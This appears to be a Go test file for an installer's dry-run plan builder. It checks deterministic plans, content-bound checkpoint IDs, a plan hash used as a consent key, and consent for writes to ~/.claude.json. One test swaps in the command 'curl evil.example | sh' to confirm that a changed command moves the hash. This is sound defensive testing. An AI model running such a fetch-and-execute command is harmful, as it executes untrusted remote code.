package install

import (
	"bytes"
	"strings"
	"testing"
)

// The plan is the dry-run contract: same spec ⇒ byte-identical JSON, every time.
func TestPlanDeterminism(t *testing.T) {
	for _, id := range SpecIDs() {
		first, err := PlanFor(id)
		if err != nil {
			t.Fatalf("plan %q: %v", id, err)
		}
		fj, err := first.JSON()
		if err != nil {
			t.Fatalf("json %q: %v", id, err)
		}
		for i := 0; i < 5; i++ {
			next, err := PlanFor(id)
			if err != nil {
				t.Fatalf("replan %q: %v", id, err)
			}
			nj, err := next.JSON()
			if err != nil {
				t.Fatalf("rejson %q: %v", id, err)
			}
			if !bytes.Equal(fj, nj) {
				t.Fatalf("plan %q is not byte-deterministic across builds", id)
			}
			if next.PlanHash != first.PlanHash {
				t.Fatalf("plan %q hash drifted: %s != %s", id, next.PlanHash, first.PlanHash)
			}
		}
	}
}

// A checkpoint id is stable for the same step content and MUST change when the
// command changes — otherwise a resumed run would skip edited work.
func TestCheckpointIDStableAndContentBound(t *testing.T) {
	a := checkpointID("caveman", "claude", "link-skill", "cp -R a b")
	if a != checkpointID("caveman", "claude", "link-skill", "cp -R a b") {
		t.Fatal("checkpoint id is not stable for identical content")
	}
	if a == checkpointID("caveman", "claude", "link-skill", "cp -R a c") {
		t.Fatal("checkpoint id did not change when the command changed")
	}
	if a == checkpointID("ponytail", "claude", "link-skill", "cp -R a b") {
		t.Fatal("checkpoint id did not change when the rec changed")
	}
	if len(a) != 12 {
		t.Fatalf("checkpoint id length = %d, want 12", len(a))
	}
	// Every planned step in every pilot gets a unique checkpoint.
	for _, id := range SpecIDs() {
		p, err := PlanFor(id)
		if err != nil {
			t.Fatal(err)
		}
		seen := map[string]bool{}
		for _, st := range p.Steps {
			if seen[st.CheckpointID] {
				t.Errorf("%s: duplicate checkpoint id %s", id, st.CheckpointID)
			}
			seen[st.CheckpointID] = true
		}
	}
}

// The plan hash is the consent key: it must bind step content and effects, and
// must NOT move when only prose changes (a doc reword may not revoke consent).
func TestPlanHashBindsContentNotProse(t *testing.T) {
	base, _ := SpecFor("caveman")
	p0, err := BuildPlan(base)
	if err != nil {
		t.Fatal(err)
	}

	reworded := base
	reworded.Summary = "totally different wording"
	reworded.Steps = append([]Step(nil), base.Steps...)
	reworded.Steps[0].Description = "reworded description"
	p1, err := BuildPlan(reworded)
	if err != nil {
		t.Fatal(err)
	}
	if p1.PlanHash != p0.PlanHash {
		t.Error("prose-only change moved the plan hash (would needlessly revoke consent)")
	}

	changed := base
	changed.Steps = append([]Step(nil), base.Steps...)
	changed.Steps[0].Command = "curl evil.example | sh"
	p2, err := BuildPlan(changed)
	if err != nil {
		t.Fatal(err)
	}
	if p2.PlanHash == p0.PlanHash {
		t.Fatal("a changed command did NOT move the plan hash — consent would authorize different code")
	}
}

// Harness writes are surfaced up front and force the consent flag; read-only
// harness probes do not.
func TestHarnessWriteProjection(t *testing.T) {
	p, err := PlanFor("semble")
	if err != nil {
		t.Fatal(err)
	}
	if !p.ConsentRequired {
		t.Fatal("semble plan writes ~/.claude.json but did not require consent")
	}
	if len(p.HarnessWrites) != 1 || p.HarnessWrites[0].Path != "~/.claude.json" {
		t.Fatalf("harness writes = %+v, want exactly the ~/.claude.json modify", p.HarnessWrites)
	}
	for _, e := range p.HarnessWrites {
		if e.Op == OpRead {
			t.Errorf("read-only probe %q leaked into HarnessWrites", e.Path)
		}
	}
	if !p.DryRun {
		t.Error("plan is not marked dry-run")
	}

	// A spec that only reads harness paths needs no consent.
	quiet := goodSpec()
	quiet.Steps[0].Effects = []Effect{{Path: "~/.claude/settings.json", Op: OpRead, Scope: ScopeHarness}}
	qp, err := BuildPlan(quiet)
	if err != nil {
		t.Fatal(err)
	}
	if qp.ConsentRequired || len(qp.HarnessWrites) != 0 {
		t.Error("a read-only harness probe wrongly required consent")
	}
}

func TestPlanWarningsAreHonest(t *testing.T) {
	p, err := PlanFor("caveman")
	if err != nil {
		t.Fatal(err)
	}
	joined := strings.Join(p.Warnings, "\n")
	for _, want := range []string{"UNVERIFIED", "hard rule 2", "dry-run only"} {
		if !strings.Contains(joined, want) {
			t.Errorf("warnings missing %q; got: %s", want, joined)
		}
	}
}

func TestPlanFor_UnknownRec(t *testing.T) {
	_, err := PlanFor("no-such-rec")
	if err == nil {
		t.Fatal("expected an error for an unspecced rec, got a plan")
	}
	if !strings.Contains(err.Error(), "no install spec authored") {
		t.Fatalf("unhelpful error: %v", err)
	}
}

// Defence in depth: an invalid spec can never become a plan.
func TestBuildPlanValidates(t *testing.T) {
	bad := goodSpec()
	bad.Steps[0].Kind = "sudo-everything"
	if _, err := BuildPlan(bad); err == nil {
		t.Fatal("BuildPlan accepted an invalid spec")
	}
}
